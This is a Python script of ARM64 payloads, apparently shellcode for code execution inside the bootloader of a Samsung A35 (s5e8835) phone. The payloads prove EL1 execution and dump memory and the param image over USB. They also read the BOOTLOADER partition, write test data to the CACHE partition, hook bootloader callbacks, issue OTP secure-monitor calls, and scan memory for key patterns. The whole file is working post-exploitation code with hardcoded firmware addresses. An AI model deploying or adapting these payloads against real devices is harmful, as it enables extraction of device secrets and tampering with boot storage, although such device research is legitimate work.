#!/usr/bin/env python3
"""A35 (s5e8835) test payloads, assembled in-process with keystone."""
from keystone import KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN, Ks


def asm(source, address=0):
    ks = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN)
    encoding, _ = ks.asm(source, address)
    return bytes(encoding)


# Writes 0x1337c0de5a5a5a5a to 0xe1000000, requests a reboot through
# reboot_in_bl (0x11863c00, bit 1), then spins.  Same shape as the M35
# payload_magic_reset_m35.S that proved EL1 execution on s5e8835.
MARKER = """
    movz x9, #0x0000
    movk x9, #0xe100, lsl #16
    movz x10, #0x5a5a
    movk x10, #0x5a5a, lsl #16
    movk x10, #0xc0de, lsl #32
    movk x10, #0x1337, lsl #48
    str x10, [x9]
    movz w10, #0x3c00
    movk w10, #0x1186, lsl #16
    ldr w11, [x10]
    orr w11, w11, #2
    str w11, [x10]
spin:
    b spin
"""


# Proves EL1 execution by calling LK's own USB TX (0xf480fe9c) with an
# 8-byte string, then setting a DRAM marker and requesting reboot.
PROOF = """
    movz w10, #0x3341
    movk w10, #0x4535, lsl #16
    movz w11, #0x314c
    movk w11, #0x4b4f, lsl #16
    str w10, [sp]
    str w11, [sp, #4]
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    movz x9, #0x0000
    movk x9, #0xe100, lsl #16
    movz x10, #0x5a5a
    movk x10, #0x5a5a, lsl #16
    movk x10, #0xc0de, lsl #32
    movk x10, #0x1337, lsl #48
    str x10, [x9]
    movz w10, #0x3c00
    movk w10, #0x1186, lsl #16
    ldr w11, [x10]
    orr w11, w11, #2
    str w11, [x10]
spin:
    b spin
"""


# Reads the first 0x40 bytes of the param image (0xf4c7d6b4) and sends them
# over LK's USB TX, then spins. Read-only: no flash write.
PARAM_DUMP = """
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x6b4
    mov x0, x9
    mov w1, #0x40
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


# Reads 8 bytes at 0xf4c7d6b4 (param magic/size) and 8 bytes at 0xf4c7d8c4
# (items 4/5) via byte copies to the aligned stack, sending each over the
# proven 8-byte USB TX, then spins.
PARAM_DUMP8 = """
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x6b4
    mov x10, sp
    mov w12, #16
copy1:
    ldrb w11, [x9], #1
    strb w11, [x10], #1
    subs w12, w12, #1
    b.ne copy1
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    movz x9, #0x0000
    movk x9, #0xf4c7, lsl #16
    add x9, x9, #0x8c4
    add x10, sp, #8
    mov w12, #8
copy2:
    ldrb w11, [x9], #1
    strb w11, [x10], #1
    subs w12, w12, #1
    b.ne copy2
    add x0, sp, #8
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


# Cosmetic fuse-screen demo: prints "KEY FUSED" and animated dots through LK's
# printf (0xf485b4d4) and spins. NO SMC, NO OTP, NO FUSE.
FUSE_DEMO = """
    movz w10, #0x454b
    movk w10, #0x2059, lsl #16
    str w10, [sp]
    movz w10, #0x5546
    movk w10, #0x4553, lsl #16
    str w10, [sp, #4]
    movz w10, #0x0a44
    str w10, [sp, #8]
    mov x0, sp
    mov w1, #0
    movz x9, #0xb4d4
    movk x9, #0xf485, lsl #16
    blr x9
    movz w12, #0x14
    movz w13, #0x2e
particle:
    strb w13, [sp, #0x10]
    strb wzr, [sp, #0x11]
    add x0, sp, #0x10
    mov w1, #0
    movz x9, #0xb4d4
    movk x9, #0xf485, lsl #16
    blr x9
    movz w14, #0x200, lsl #16
delay:
    subs w14, w14, #1
    b.ne delay
    subs w12, w12, #1
    b.ne particle
spin:
    b spin
"""


# Read-only OTP state scan: SMC 0xC2001014 with selectors 0x101, 0x112, 0x113,
# each result reported with an 8-byte USB TX, then spins.
# NO write/use selector is ever issued.
OTP_SCAN = """
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x101
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp]
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x112
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp, #8]
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x113
    mov x2, #0
    mov x3, #0
    smc #0
    str x0, [sp, #0x10]
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #8
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #0x10
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
"""


CLEAN_RANGE = """
clean_range:
    cbz x1, clean_done
    mrs x9, ctr_el0
    lsr x9, x9, #16
    and x9, x9, #0xf
    mov w10, #4
    lsl x9, x10, x9
    sub x11, x9, #1
    bic x0, x0, x11
    add x1, x1, x0
    add x1, x1, x11
clean_loop:
    cmp x0, x1
    b.hs clean_done
    dc civac, x0
    add x0, x0, x9
    b clean_loop
clean_done:
    dsb sy
    isb
    ret
"""

INVAL_RANGE = """
inval_range:
    cbz x1, inval_done
    mrs x9, ctr_el0
    lsr x9, x9, #16
    and x9, x9, #0xf
    mov w10, #4
    lsl x9, x10, x9
    sub x11, x9, #1
    bic x0, x0, x11
    add x1, x1, x0
    add x1, x1, x11
inval_loop:
    cmp x0, x1
    b.hs inval_done
    dc ivac, x0
    add x0, x0, x9
    b inval_loop
inval_done:
    dsb sy
    isb
    ret
"""

# Writes a 64-bit counter pattern to 512 bytes of CACHE (LUN 0, sector
# 0x1AD0000) and reports the blk_bwrite return code.
BLK_WRITE = """
    movz x9, #0xbeef
    movk x9, #0xdead, lsl #16
    movk x9, #0x1234, lsl #32
    movk x9, #0x5678, lsl #48
    mov w10, #0
fill:
    str x9, [sp, x10]
    add x9, x9, #1
    add w10, w10, #8
    cmp w10, #0x200
    b.ne fill
    mov x0, sp
    mov w1, #0x200
    bl clean_range
    mov x0, sp
    mov w1, #0
    movz w2, #0x0000
    movk w2, #0x01ad, lsl #16
    mov w3, #0x200
    movz x16, #0x7d98
    movk x16, #0xf484, lsl #16
    blr x16
    str w0, [sp, #0x200]
    mov w8, #1
    str w8, [sp, #0x204]
    add x0, sp, #0x200
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
""" + CLEAN_RANGE

# Reads 512 bytes of the BOOTLOADER partition (LUN 0, sector 0x14000) and
# reports the first word plus the blk_bread return code. Pure read.
BLK_READ = """
    mov x0, sp
    mov w1, #0x200
    bl inval_range
    mov x0, sp
    mov w1, #0
    movz w2, #0x4000
    movk w2, #0x0001, lsl #16
    mov w3, #0x200
    movz x16, #0x7b9c
    movk x16, #0xf484, lsl #16
    blr x16
    str w0, [sp, #0x200]
    mov x0, sp
    mov w1, #0x200
    bl inval_range
    mov x0, sp
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
    add x0, sp, #0x200
    mov w1, #8
    movz x9, #0xfe9c
    movk x9, #0xf480, lsl #16
    blr x9
spin:
    b spin
""" + INVAL_RANGE


def mem_dump(addr, chunks):
    """Payload that TXes `chunks` x 8 bytes from addr, then spins.

    Uses callee-saved x19/x20 because the TX function may clobber x0-x15.
    """
    return f"""
    movz x19, #{addr & 0xFFFF:#x}
    movk x19, #{(addr >> 16) & 0xFFFF:#x}, lsl #16
    movk x19, #{(addr >> 32) & 0xFFFF:#x}, lsl #32
    mov w20, #{chunks}
dump_loop:
    ldr x13, [x19]
    str x13, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    add x19, x19, #8
    subs w20, w20, #1
    b.ne dump_loop
spin:
    b spin
    """


def wrap_marker(cave):
    """Hook wrapper installed at `cave`: marks DRAM, then calls the original.

    The original sd0 submit callback is 0xf482c870 (static, from the
    registration code). The wrapper preserves all argument registers.
    """
    return f"""
    sub sp, sp, #0x110
    stp x29, x30, [sp]
    stp x0, x1, [sp, #0x10]
    stp x2, x3, [sp, #0x20]
    stp x4, x5, [sp, #0x30]
    stp x6, x7, [sp, #0x40]
    stp x8, x9, [sp, #0x50]
    movz x8, #0x3341
    movk x8, #0x4235, lsl #16
    movz x9, #0x0400
    movk x9, #0xf4f0, lsl #16
    str x8, [x9]
    ldp x0, x1, [sp, #0x10]
    ldp x2, x3, [sp, #0x20]
    ldp x4, x5, [sp, #0x30]
    ldp x6, x7, [sp, #0x40]
    ldp x8, x9, [sp, #0x50]
    movz x10, #0xc870
    movk x10, #0xf482, lsl #16
    blr x10
    movz w0, #0x5a5a
    ldp x29, x30, [sp]
    add sp, sp, #0x110
    ret
    """


def smp_marker_wrapper(marker_addr=0xF4F00400, value=0x1337C0DE):
    """Drop-in replacement for the SMP worker getter 0xf4864b4c.

    Writes `value` to `marker_addr` (EL1, SMP worker thread context), then
    records SCTLR_EL1 (+8), DAIF (+0x10) and CurrentEL (+0x18), then returns
    the same value as the original getter: ldr w0, [x0, #0x28].
    """
    lo = value & 0xFFFF
    hi = (value >> 16) & 0xFFFF
    return f"""
    movz x9, #{marker_addr & 0xFFFF:#x}
    movk x9, #{(marker_addr >> 16) & 0xFFFF:#x}, lsl #16
    movz w10, #{lo:#x}
    movk w10, #{hi:#x}, lsl #16
    str w10, [x9]
    mrs x11, sctlr_el1
    str x11, [x9, #8]
    mrs x11, daif
    str x11, [x9, #0x10]
    mrs x11, currentel
    str x11, [x9, #0x18]
    ldr w0, [x0, #0x28]
    ret
    """


def slot_names():
    """TX the first 8 bytes of every device-node name in the sd array."""
    return """
    movz x19, #0x7d48
    movk x19, #0xf4c7, lsl #16
    movz x21, #0x7d40
    movk x21, #0xf4c7, lsl #16
    ldr w20, [x21]
    str x20, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    cbz w20, done
name_loop:
    ldr x22, [x19, #0x18]
    cbz x22, no_name
    ldr x23, [x22]
    b send_name
no_name:
    mov x23, xzr
send_name:
    str x23, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    add x19, x19, #0x130
    subs w20, w20, #1
    b.ne name_loop
done:
spin:
    b spin
    """


CRC32 = """
crc32:
    mvn w2, wzr
    movz w8, #0x8320
    movk w8, #0xedb8, lsl #16
crc_byte:
    cbz x1, crc_done
    ldrb w4, [x0], #1
    eor w2, w2, w4
    mov w5, #8
crc_bit:
    lsr w6, w2, #1
    and w7, w2, #1
    cbz w7, crc_skip
    eor w6, w6, w8
crc_skip:
    mov w2, w6
    subs w5, w5, #1
    b.ne crc_bit
    sub x1, x1, #1
    b crc_byte
crc_done:
    mvn w2, w2
    ret
"""

# Read-only OTP state check: builds otp_data from the 32-byte key staged at
# 0xc5400000 and issues SMC 0xC2001014 with x1=0x100 (CHECK, no write).
OTP_STATE = """
    mov x0, sp
    mov w1, #0xa0
zero_loop:
    cbz w1, zero_done
    strb wzr, [x0], #1
    subs w1, w1, #1
    b.ne zero_loop
zero_done:
    movz x0, #0x0000
    movk x0, #0xc540, lsl #16
    mov x1, sp
    mov w2, #0x20
copy_loop:
    cbz w2, copy_done
    ldrb w3, [x0], #1
    strb w3, [x1], #1
    subs w2, w2, #1
    b.ne copy_loop
copy_done:
    mov w8, #0x20
    str w8, [sp, #0x80]
    movz x0, #0x0000
    movk x0, #0xc540, lsl #16
    mov x1, #0x20
    bl crc32
    str w2, [sp, #0x84]
    mov x0, sp
    mov w1, #0xa0
    bl clean_range
    movz x0, #0x1014
    movk x0, #0xc200, lsl #16
    mov w1, #0x100
    mov x2, sp
    mov x3, #0
    smc #0
    str x0, [sp, #0xa0]
    add x0, sp, #0xa0
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
spin:
    b spin
""" + CLEAN_RANGE + CRC32


def scan_keys(patterns, mask32=False):
    """Scan LK BSS for several 8-byte patterns.

    Each hit is TXed as ((index+1) << 32) | address; the final frame is
    0xffffffffffffffff.  No frame is sent for a pattern without hits.
    mask32 compares only the low 32 bits (PAC-signed pointers keep those).
    """
    compare = "cmp w8, w21" if mask32 else "cmp x8, x21"
    blocks = []
    for idx, pat in enumerate(patterns):
        v = int.from_bytes(pat, "little")
        tag = idx + 1
        blocks.append(f"""
    movz x19, #0x4000
    movk x19, #0xf4c4, lsl #16
    movz x20, #0x7270
    movk x20, #0xf508, lsl #16
    movz x21, #{v & 0xFFFF:#x}
    movk x21, #{(v >> 16) & 0xFFFF:#x}, lsl #16
    movk x21, #{(v >> 32) & 0xFFFF:#x}, lsl #32
    movk x21, #{(v >> 48) & 0xFFFF:#x}, lsl #48
    mov w22, #0
scan_loop_{idx}:
    cmp x19, x20
    b.hs scan_done_{idx}
    ldr x8, [x19]
    {compare}
    b.ne scan_next_{idx}
    movz x8, #{tag:#x}
    lsl x8, x8, #32
    orr x8, x8, x19
    str x8, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
    add w22, w22, #1
    cmp w22, #0x10
    b.hs scan_done_{idx}
scan_next_{idx}:
    add x19, x19, #8
    b scan_loop_{idx}
scan_done_{idx}:
    nop
""")
    return "\n".join(blocks) + """
    mov x8, #-1
    str x8, [sp]
    mov x0, sp
    mov w1, #8
    movz x14, #0xfe9c
    movk x14, #0xf480, lsl #16
    blr x14
spin:
    b spin
"""


if __name__ == "__main__":
    for name in ("MARKER", "PROOF", "PARAM_DUMP", "PARAM_DUMP8", "FUSE_DEMO",
                 "OTP_SCAN", "BLK_WRITE", "BLK_READ", "OTP_STATE"):
        code = asm(globals()[name])
        print(f"{name}: {len(code)} bytes")
        print(code.hex())
